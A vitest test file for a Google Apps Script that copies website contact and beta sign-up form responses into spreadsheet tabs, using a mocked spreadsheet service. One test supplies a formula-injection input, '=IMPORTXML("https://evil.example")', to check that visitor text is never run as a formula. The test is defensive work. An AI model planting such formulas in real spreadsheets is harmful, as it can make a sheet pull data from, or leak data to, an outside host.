// Runs Code.gs against a small stand-in for Google's spreadsheet service.
import { readFileSync } from "node:fs";
import { beforeEach, describe, expect, it, vi } from "vitest";

// What a real cell makes of a value, whatever its number format: text that starts
// with "=" runs, and a leading apostrophe keeps the rest as text and is not shown.
const typed = (value) => {
  if (typeof value !== "string") return value;
  if (value.startsWith("'")) return value.slice(1);
  return value.startsWith("=") ? { formula: value } : value;
};

class Sheet {
  constructor(name) {
    this.name = name;
    this.cells = [];
    this.maxRows = 1000;
    this.maxColumns = 26;
  }
  getName() { return this.name; }
  setName(name) { this.name = name; return this; }
  getMaxRows() { return this.maxRows; }
  getMaxColumns() { return this.maxColumns; }
  insertRowsAfter(_after, count) { this.maxRows += count; }
  insertColumnsAfter(_after, count) { this.maxColumns += count; }
  getLastRow() {
    return this.cells.reduce((last, row, i) => (row?.some((cell) => cell !== "" && cell !== undefined) ? i + 1 : last), 0);
  }
  getLastColumn() {
    return this.cells.reduce((last, row) => Math.max(last, (row ?? []).reduce((end, cell, i) => (cell !== "" && cell !== undefined ? i + 1 : end), 0)), 0);
  }
  setColumnWidth() { return this; }
  setFrozenRows(rows) { this.frozen = rows; }
  getRange(row, column, rows = 1, columns = 1) {
    if (typeof row === "string") {
      const [, letter, first, last = first] = /^([A-Z])(\d+)(?::[A-Z](\d+))?$/.exec(row);
      return this.getRange(Number(first), letter.charCodeAt(0) - 64, last - first + 1, 1);
    }
    if (row + rows - 1 > this.maxRows || column + columns - 1 > this.maxColumns) throw new Error("outside the sheet");
    const range = {
      setValues: (values) => {
        expect([values.length, values[0].length]).toEqual([rows, columns]);
        values.forEach((line, i) => line.forEach((value, j) => { (this.cells[row - 1 + i] ??= [])[column - 1 + j] = typed(value); }));
        return range;
      },
      setValue: (value) => range.setValues([[value]]),
      getDisplayValues: () => Array.from({ length: rows }, (_, i) => Array.from({ length: columns }, (_, j) => String(this.cells[row - 1 + i]?.[column - 1 + j] ?? ""))),
      createFilter: () => { this.filtered = true; },
    };
    for (const chained of ["setNumberFormat", "setFontWeight", "setVerticalAlignment", "setHorizontalAlignment", "setWrap", "protect", "setDescription", "setWarningOnly"]) range[chained] = () => range;
    return range;
  }
  column(header) {
    const at = this.cells[0].indexOf(header);
    return this.cells.slice(1).map((row) => row?.[at] ?? "");
  }
}

const contact = (id, over = {}) => ({ id, created_at: "2026-12-01T00:25:07Z", name: `Name ${id}`, email: `${id}@example.com`, affiliation: null, purpose: "Other", message: "Hello", ...over });
const beta = (id, over = {}) => ({ id, created_at: "2026-11-11T20:08:24Z", first_name: "A", last_name: "B", institutional_email: "a@example.edu", institution: "U", discipline: "Maths", orcid: null, interest: "Mensura", interest_other: null, heard_about: null, oa_challenges: null, publish_timeframe_months: 6, ...over });

let sheets, answer, script, requests;
const tab = (name) => sheets.find((sheet) => sheet.name === name);

beforeEach(() => {
  sheets = [new Sheet("Sheet1")];
  answer = { code: 200, body: { contact_messages: [contact("c1"), contact("c2")], beta_signups: [beta("b1")] } };
  requests = [];
  const store = new Map();
  const book = {
    getSheets: () => sheets,
    getNumSheets: () => sheets.length,
    getSheetByName: (name) => tab(name) ?? null,
    insertSheet: (name, position) => { const sheet = new Sheet(name); sheets.splice(position, 0, sheet); return sheet; },
    getSpreadsheetTimeZone: () => "America/New_York",
  };
  const trigger = { timeBased: () => trigger, everyMinutes: () => trigger, forSpreadsheet: () => trigger, onOpen: () => trigger, create: vi.fn() };
  const google = {
    SpreadsheetApp: { getActive: () => book },
    PropertiesService: { getScriptProperties: () => ({ getProperty: (key) => store.get(key) ?? null, setProperty: (key, value) => store.set(key, value) }) },
    LockService: { getDocumentLock: () => ({ tryLock: () => true, releaseLock: () => {} }) },
    ScriptApp: { getProjectTriggers: () => [], newTrigger: () => trigger, deleteTrigger: () => {} },
    Utilities: { getUuid: () => "00000000-0000-4000-8000-000000000000", computeDigest: () => [0, -1, 16], DigestAlgorithm: {}, formatDate: () => "2026-12-24 02:00" },
    UrlFetchApp: { fetch: (url, options) => { requests.push([url, options]); return { getResponseCode: () => answer.code, getContentText: () => JSON.stringify(answer.body) }; } },
    console: { log: vi.fn() },
  };
  const source = readFileSync(`${import.meta.dirname}/Code.gs`, "utf8");
  script = new Function(...Object.keys(google), `${source}\nreturn { setUp, sync };`)(...Object.values(google));
  script.setUp();
});

describe("form responses sheet", () => {
  it("fills an empty spreadsheet with every response from both forms", () => {
    script.sync();
    expect(sheets.map((sheet) => sheet.name)).toEqual(["Contact", "Beta sign-ups", "About"]);
    expect(tab("Contact").column("ID")).toEqual(["c1", "c2"]);
    expect(tab("Contact").column("Submitted")[0]).toEqual(new Date("2026-12-01T00:25:07Z"));
    expect(tab("Beta sign-ups").column("Publishing within (months)")).toEqual([6]);
    expect(tab("About").cells[4][1]).toBe("Contact: 2, Beta sign-ups: 1");
    expect(requests[0][1].headers["x-sheet-key"]).toHaveLength(72);
  });

  it("adds only what is missing, and leaves the team's edits, notes and order alone", () => {
    script.sync();
    const sheet = tab("Contact");
    sheet.cells[0].push("Status");
    sheet.cells[1][1] = "Corrected name";
    sheet.cells[1].push("Replied");
    sheet.cells = [sheet.cells[0], sheet.cells[2], sheet.cells[1]]; // sorted the other way
    answer.body.contact_messages.push(contact("c3"));
    script.sync();
    script.sync();
    expect(sheet.column("ID")).toEqual(["c2", "c1", "c3"]);
    expect(sheet.column("Name")).toEqual(["Name c2", "Corrected name", "Name c3"]);
    expect(sheet.column("Status")).toEqual(["", "Replied", ""]);
  });

  it("follows a column that was moved", () => {
    script.sync();
    const sheet = tab("Contact");
    sheet.cells.forEach((row) => row.unshift(...row.splice(5, 1))); // Message first
    answer.body.contact_messages.push(contact("c3", { message: "Moved" }));
    script.sync();
    expect(sheet.cells[0][0]).toBe("Message");
    expect(sheet.column("Message")).toEqual(["Hello", "Hello", "Moved"]);
    expect(sheet.column("Email")[2]).toBe("c3@example.com");
  });

  it("gives a question added to a form its own column, for old responses too", () => {
    script.sync();
    answer.body.contact_messages = [contact("c1", { phone_number: "+1 555" }), contact("c2", { phone_number: null }), contact("c3", { phone_number: "123" })];
    script.sync();
    expect(tab("Contact").column("Phone number")).toEqual(["+1 555", "", "123"]);
  });

  it("brings a deleted row back", () => {
    script.sync();
    tab("Contact").cells.splice(1, 1);
    script.sync();
    expect(tab("Contact").column("ID")).toEqual(["c2", "c1"]);
  });

  it("writes what a visitor typed as text, never as a formula", () => {
    const typedByVisitors = ['=IMPORTXML("https://evil.example")', "+1 555 0100", "'quoted'", "0012", "TRUE", ""];
    answer.body.contact_messages = typedByVisitors.map((name, i) => contact(`c${i}`, { name }));
    script.sync();
    expect(tab("Contact").column("Name")).toEqual(typedByVisitors);
  });

  it("grows past the sheet's first thousand rows", () => {
    answer.body.contact_messages = Array.from({ length: 1500 }, (_, i) => contact(`c${i}`));
    script.sync();
    expect(tab("Contact").column("ID")).toHaveLength(1500);
  });

  it("stops, and says why, when it cannot tell new responses from old ones", () => {
    script.sync();
    const sheet = tab("Contact");
    sheet.cells[0][sheet.cells[0].indexOf("ID")] = "Reference";
    expect(() => script.sync()).toThrow('no "ID" header');
    expect(tab("About").cells[3][1]).toContain('no "ID" header');
    expect(sheet.cells).toHaveLength(3);
  });

  it("reports a refused request on the About tab and adds nothing", () => {
    answer = { code: 401, body: {} };
    expect(() => script.sync()).toThrow("answered 401");
    expect(tab("About").cells[3][1]).toContain("answered 401");
    expect(tab("Contact")).toBeUndefined();
  });
});
